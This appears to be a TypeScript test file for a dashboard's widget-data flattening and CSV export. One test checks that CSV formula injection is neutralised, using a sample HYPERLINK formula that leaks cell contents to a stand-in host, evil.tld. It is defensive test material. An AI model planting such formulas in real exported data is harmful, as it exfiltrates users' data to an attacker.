import { WIDGET_CATALOG } from '@landfall/widget-catalog';
import { flattenWidgetData, toCsv } from './flatten';

const example = (type: keyof typeof WIDGET_CATALOG): Record<string, unknown> =>
  WIDGET_CATALOG[type].example as unknown as Record<string, unknown>;

describe('flattenWidgetData (R9)', () => {
  it('chart: one row per point per series', () => {
    const t = flattenWidgetData('chart', example('chart'));
    expect(t.columns).toEqual(['series', 't', 'v']);
    expect(t.rows).toHaveLength(10);
    expect(t.rows[0]).toEqual(['eu-west-1', '2026-09-04T14:00:00Z', 0.3]);
    expect(t.rows[9]).toEqual(['us-east-1', '2026-09-04T14:45:00Z', 0.4]);
  });
  it('table: column labels in order, cells by key, {v, tone} flattened to v', () => {
    const data = example('table');
    const t = flattenWidgetData('table', data);
    expect(t.columns).toEqual(['Path', 'Code', 'Count 5m', 'Share']);
    expect(t.rows[0]).toEqual(['/api/checkout/session', 502, 4812, 18.2]);
    const toned = flattenWidgetData('table', {
      columns: [{ key: 'a', label: 'A', type: 'status' }, { key: 'b', label: 'B', type: 'string' }],
      rows: [{ a: { v: 'ok', tone: 'good' } }],
    });
    expect(toned.rows).toEqual([['ok', null]]);
  });
  it('logView: t, level, message, fields as JSON', () => {
    const t = flattenWidgetData('logView', example('logView'));
    expect(t.columns).toEqual(['t', 'level', 'message', 'fields']);
    expect(t.rows).toHaveLength(2);
    expect(t.rows[1]).toEqual(['2026-09-04T14:33:05Z', 'warn', 'target i-0a1 draining (2/6 healthy)', null]);
    const withFields = flattenWidgetData('logView', { lines: [{ message: 'm', fields: { a: 1 } }] });
    expect(withFields.rows[0]).toEqual([null, null, 'm', '{"a":1}']);
  });
  it('timeline: t, kind, label, detail, correlated, tone', () => {
    const t = flattenWidgetData('timeline', example('timeline'));
    expect(t.columns).toEqual(['t', 'kind', 'label', 'detail', 'correlated', 'tone']);
    expect(t.rows[0]).toEqual(['2026-09-04T14:32:00Z', 'deploy', 'web-edge #4127 · task def :47', null, 0.94, null]);
    const bool = flattenWidgetData('timeline', { events: [{ t: 'x', label: 'l', correlated: true }] });
    expect(bool.rows[0][4]).toBe('true');
  });
  it('geo: one row per point with the data-level unit as fallback', () => {
    const t = flattenWidgetData('geo', example('geo'));
    expect(t.columns).toEqual(['id', 'place', 'label', 'lat', 'lon', 'value', 'unit', 'tone', 'peakTone', 'pulse', 'detail']);
    expect(t.rows).toHaveLength(4);
    expect(t.rows[0]).toEqual([null, 'eu-west-1', 'eu-west-1 · 12.4% 5xx', null, null, 12.4, '%', 'critical', null, 'true', null]);
  });
  it('stat: one row, the sparkline is not a column', () => {
    const t = flattenWidgetData('stat', example('stat'));
    expect(t.columns).toEqual(['value', 'unit', 'decimals', 'delta', 'deltaLabel', 'trend', 'baseline', 'baselineLabel']);
    expect(t.rows).toEqual([[6.7, '%', 1, 6.4, '↑ 22×', 'up', 0.3, 'baseline 0.3%']]);
  });
  it('codeFinding: the code ref row plus one row per snippet line', () => {
    const t = flattenWidgetData('codeFinding', example('codeFinding'));
    expect(t.columns).toEqual(['provider', 'owner', 'repo', 'ref', 'path', 'lineStart', 'lineEnd', 'permalink', 'line', 'code']);
    expect(t.rows).toHaveLength(3);
    expect(t.rows[0]).toEqual([
      'github',
      'acme',
      'web-edge',
      '9f3c1e2a',
      'src/origin.ts',
      41,
      44,
      'https://github.com/acme/web-edge/blob/9f3c1e2a/src/origin.ts#L41-L44',
      null,
      null,
    ]);
    expect(t.rows[1].slice(8)).toEqual([41, 'const ttl = 120;']);
    expect(t.rows[2].slice(8)).toEqual([42, 'export const origin = alb("web-edge-tg", { ttl });']);
  });
  it('unknown type or null data: one JSON row', () => {
    expect(flattenWidgetData('mystery', { a: 1 })).toEqual({ columns: ['json'], rows: [['{"a":1}']] });
    expect(flattenWidgetData('chart', null)).toEqual({ columns: ['json'], rows: [['null']] });
  });
});

describe('toCsv (RFC-4180)', () => {
  it('quotes commas, quotes and newlines, doubles quotes, CRLF records, BOM prefix', () => {
    const csv = toCsv(['a', 'b,c'], [['plain', 'has,comma'], ['say "hi"', 'line1\nline2'], [null, 3]]);
    expect(csv.charCodeAt(0)).toBe(0xfeff);
    expect(csv.slice(1)).toBe(['a,"b,c"', 'plain,"has,comma"', '"say ""hi""","line1\nline2"', ',3'].join('\r\n'));
  });
  it('neutralises formula-shaped strings (CWE-1236) and leaves numbers alone', () => {
    const csv = toCsv(['msg', 'n'], [
      ['=HYPERLINK("http://evil.tld/leak?x="&A1,"open")', -3],
      ['+cmd', 1],
      ['-1 fewer', 2],
      ['@SUM(A1)', 3],
      ['\tlead tab', 4],
      ["it's fine", 5],
    ]).slice(1).split('\r\n');
    expect(csv[1]).toBe('"\'=HYPERLINK(""http://evil.tld/leak?x=""&A1,""open"")",-3');
    expect(csv[2]).toBe('"\'+cmd",1');
    expect(csv[3]).toBe('"\'-1 fewer",2');
    expect(csv[4]).toBe('"\'@SUM(A1)",3');
    expect(csv[5]).toBe('"\'\tlead tab",4');
    // an apostrophe inside a normal string is quoted, not prefixed
    expect(csv[6]).toBe('"it\'s fine",5');
  });
  it('round trips a catalogue table', () => {
    const { columns, rows } = flattenWidgetData('table', WIDGET_CATALOG.table.example as unknown as Record<string, unknown>);
    expect(toCsv(columns, rows).split('\r\n')).toHaveLength(3);
  });
});
